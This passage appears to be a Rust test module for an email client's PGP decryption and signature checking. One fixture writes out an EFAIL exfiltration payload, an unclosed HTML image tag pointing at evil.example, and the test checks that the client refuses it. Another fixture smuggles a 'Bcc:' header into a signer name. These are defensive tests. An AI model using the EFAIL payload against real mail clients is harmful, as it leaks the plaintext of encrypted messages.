        assert_eq!((o.signature, o.signer.as_str(), o.fingerprint.as_str(), o.trusted), ("good", "Ada Bcc: x <ada@example.invalid>", "ABCDEF0123", true));
        assert_eq!(parse_status("[GNUPG:] ERRSIG AAAA 1 2 00 1 9\n").signature, "unknownKey");
        assert_eq!(parse_status("[GNUPG:] BADSIG AAAA Mallory\n").signature, "bad");
        assert_eq!(parse_status("[GNUPG:] REVKEYSIG AAAA Old\n").signature, "revoked");
    }

    #[test]
    fn only_well_formed_encrypted_messages_are_offered() {
        let block = "-----BEGIN PGP MESSAGE-----\n\nhQEMA\n-----END PGP MESSAGE-----";
        assert_eq!(sealed_kind(&text_resource(block)), Some(Sealed::Inline));
        assert_eq!(sealed_kind(&text_resource(&format!("Merhaba\n{block}\nimza"))), Some(Sealed::Inline));
        assert_eq!(armored_block(format!("Merhaba\n{block}\nimza").as_bytes()), Some(block.as_bytes()), "only the block");
        assert_eq!(sealed_kind(&text_resource(&format!("{block}\n{block}"))), None, "two blocks");
        assert_eq!(sealed_kind(&text_resource(&format!("quoted> {block}"))), None, "not on its own line");
        assert_eq!(sealed_kind(&text_resource("hello")), None);
        // PGP/MIME with an extra part beside the ciphertext is refused (EFAIL).
        let mime = |extra: &str| resource(format!(
            "Subject: S\r\nMIME-Version: 1.0\r\nContent-Type: multipart/encrypted; protocol=\"application/pgp-encrypted\"; boundary=\"b\"\r\n\r\n--b\r\nContent-Type: application/pgp-encrypted\r\n\r\nVersion: 1\r\n\r\n--b\r\nContent-Type: application/octet-stream\r\n\r\n{block}\r\n{extra}--b--\r\n").as_bytes());
        let good = mime("");
        assert_eq!(sealed_kind(&good), Some(Sealed::Mime));
        assert_eq!(ciphertext(&good, Sealed::Mime).unwrap().trim_ascii(), block.as_bytes());
        let efail = mime("--b\r\nContent-Type: text/html\r\n\r\n<img src=\"https://evil.example/?\r\n");
        assert_eq!(ciphertext(&efail, Sealed::Mime), Err("pgp_invalid_message"));
    }

    #[tokio::test]
    async fn a_pgp_mime_message_opens_with_its_envelope_and_nothing_else() {
        let Some(keyring) = Keyring::new() else {
            eprintln!("SKIPPED: GnuPG is not installed");
            return;
        };
        keyring.generate("me@example.invalid");
        let key = lookup("me@example.invalid").unwrap().unwrap();
        let sealed = seal(RAW, "=_test_read", &[key.fingerprint], &[]).unwrap();
        let resource = resource(&sealed);
        assert_eq!(sealed_kind(&resource), Some(Sealed::Mime));
        let (opened, info) = open_sealed(&resource).await.unwrap();
        assert_eq!(info["kind"], "pgp/mime");
        assert_eq!(info["signature"], "none");
        let payload = &opened["payload"];
        assert_eq!(payload["mimeType"], "text/html");
        let html = String::from_utf8(part_bytes(payload).unwrap()).unwrap();
        assert!(html.contains("Gizli <b>gövde</b>"), "{html}");
        let names: Vec<&str> = payload["headers"].as_array().unwrap().iter().filter_map(|h| h["name"].as_str()).collect();
        assert!(names.contains(&"Subject") && names.contains(&"From") && names.contains(&"Date"));
        assert_eq!(names.iter().filter(|n| n.eq_ignore_ascii_case("content-type")).count(), 1, "only the inner type: {names:?}");
        assert_eq!(opened["id"], "m1");
        assert_eq!(opened["snippet"], "", "no plaintext snippet to cache");
        drop(keyring);
    }

    #[tokio::test]
    async fn an_inline_signed_message_says_who_signed_it() {
        let Some(keyring) = Keyring::new() else {
            eprintln!("SKIPPED: GnuPG is not installed");
            return;
        };
        keyring.generate("me@example.invalid");
        let armored = keyring.run(
            &["--armor", "--trust-model", "always", "--pinentry-mode", "loopback", "--passphrase", "",
              "--local-user", "me@example.invalid", "--recipient", "me@example.invalid", "--sign", "--encrypt"],
            "Satır içi gizli metin\n".as_bytes(),
        );
        let text = format!("Merhaba,\n{}\nsaygılar", String::from_utf8(armored).unwrap().trim_end());
        let (opened, info) = open_sealed(&text_resource(&text)).await.unwrap();
        assert_eq!(info["kind"], "pgp/inline");
        assert_eq!(info["signature"], "good");
        assert!(info["signer"].as_str().unwrap().contains("me@example.invalid"));
        assert_eq!(info["fingerprint"].as_str().unwrap().len(), 40);
        let body = String::from_utf8(part_bytes(&opened["payload"]).unwrap()).unwrap();
        assert_eq!(body.trim_end(), "Satır içi gizli metin", "the text around the block is not shown");
        drop(keyring);
    }

    #[tokio::test]
    async fn without_the_secret_key_nothing_opens() {
        let Some(keyring) = Keyring::new() else {
            eprintln!("SKIPPED: GnuPG is not installed");
            return;
        };
        keyring.generate("me@example.invalid");
        let fingerprint = lookup("me@example.invalid").unwrap().unwrap().fingerprint;
        let sealed = seal(RAW, "=_test_nokey", std::slice::from_ref(&fingerprint), &[]).unwrap();
        keyring.run(&["--yes", "--delete-secret-keys", &fingerprint], b"");
        assert_eq!(open_sealed(&resource(&sealed)).await.err(), Some("pgp_no_secret_key"));
        assert_eq!(open_sealed(&resource(RAW)).await.err(), Some("pgp_not_encrypted"));
        drop(keyring);
    }
}
